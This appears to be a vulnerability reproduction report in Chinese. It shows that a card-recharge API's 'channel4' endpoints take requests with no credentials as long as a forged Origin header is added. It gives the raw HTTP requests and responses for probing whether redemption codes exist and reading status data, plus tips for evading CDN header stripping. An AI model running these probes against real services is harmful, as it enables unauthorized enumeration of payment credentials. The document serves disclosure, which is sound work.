# 复现（零凭据，仅在请求头加一行）

## 前置
- 目标 443 可达（Cloudflare 前置亦可）
- 无需账号、Cookie、Bearer、签名；**只需伪造一个 HTTP 头**
- 直连（`curl --noproxy '*'`），串行 ≥1.5s

## 0) 阴性基线：确认该端点确有 Origin 门控
```http
POST /api/card-recharge/channel4/check HTTP/2
Host: <HOST>
Content-Type: application/json
(不发送 Origin / Referer)

{"code":"ZZ-NOT-A-REAL-CODE-0000"}
```
```http
HTTP/2 403, 111B
{"ok":false,"code":"INVALID_ORIGIN","message":"请从充值页面打开 ...","data":null}
```

## 1) 核心：只加一个可任意伪造的头即进业务逻辑
```http
POST /api/card-recharge/channel4/check HTTP/2
Host: <HOST>
Content-Type: application/json
Origin: https://<HOST>

{"code":"ZZ-NOT-A-REAL-CODE-0000"}
```
```http
HTTP/2 404, 123B
{"code":"CARD_NOT_FOUND","data":null,"message":"兑换凭证不存在或不属于当前服务","request_id":null,"success":false}
```
⇒ 零 Cookie、零 Bearer 直达业务逻辑，且拿到**兑换凭证存在性判据**（不存在 → `CARD_NOT_FOUND` 404）。

## 2) 字段校验层在业务层之前（枚举 oracle 的阴性基准）
```http
POST /api/card-recharge/channel4/check
Origin: https://<HOST>

{"code":"abcde"}
```
```http
HTTP/2 400, 127B
{"code":"INVALID_REQUEST","data":null,"message":"提交内容不正确，请检查后重试"}
```
长度 <8 或 >128 统一 400 ⇒ 404/`CARD_NOT_FOUND` 是「格式合法但查无此卡」的稳定可判别态。

## 3) status 面：零凭据返回完整强刷恢复信封骨架
```http
POST /api/card-recharge/channel4/status
Origin: https://<HOST>

{"code":"ZZ-NOT-A-REAL-CODE-0000","request_id":"nonexistentprobe0000"}
```
```http
HTTP/2 404, 328B
{"code":"REQUEST_NOT_FOUND","data":{"completed_at":null,"credential_options":[],"plan":null,
 "product_type":null,"requires_manual_review":true,"stop_polling":true,
 "retry_after_seconds":null,"state":"unavailable"},
 "message":"未找到可核对的原充值记录；如已提交，请联系客服"}
```
查询按 `(code, request_id)` 二元组绑定：4 个不同不存在 rid 返回完全同构 328B ⇒ 只猜 request_id 无法跨凭证读单。

## 4) 阴性对照：同逻辑的 v1 路径要求 Bearer
```http
POST /api/v1/recharge/claude-remedy/check
Origin: https://<HOST>

{"code":"ZZ-NOT-A-REAL-CODE-0000"}
```
```http
HTTP/2 401, 100B
{"code":"AUTH_INVALID","data":null,"message":"请求认证失败","request_id":null,"success":false}
```
⇒ Origin 头不构成鉴权；channel4 面是**独立的弱鉴权实现**，不是全局设计。

## 5) Origin 白名单是硬编码单域（判别是否真为 soft-origin gate）
| Origin 值 | 结果 |
|---|---|
| `https://<HOST>` | 通过（进入业务层） |
| `https://evil.example` | 403 INVALID_ORIGIN |
| `null` | 403 |
| `http://localhost` | 403 |
| 同运营方其它域 | 403 |

## 前端侧交叉确认
从站点 chunk 可见浏览器是这样调用的：
```js
fetch('/api/card-recharge/channel4/claude-remedy/'+e, {credentials:'same-origin'})
```
即设计意图只是防跨站，服务端却把它当成唯一准入判据。

## 影响边界
- 零凭据可达的是**存在性 oracle + 状态信封读取**，不是直接兑换或提现
- 需要真实兑换凭证码才能进一步触发 submit；`claude-remedy/check` 对不存在码回 409 `ORIGINAL_ORDER_NOT_SUCCESSFUL`（同 header）
- 定级 medium：弱鉴权实现 + 可枚举面，是资金链路（兑换凭证）情报级入口

## 失败常见原因
- 忘了带 `Origin` → 403 INVALID_ORIGIN（这是特征不是失败）
- 带 `Origin: null` 或 `http://` 变体 → 仍 403（白名单是完整 scheme+host）
- 走 CDN 回源被剥离 Origin → 表现为 403，需钉源站 IP
- 目标已改为真正校验 Referer+签名/Token → 401/403 全覆盖，本条不成立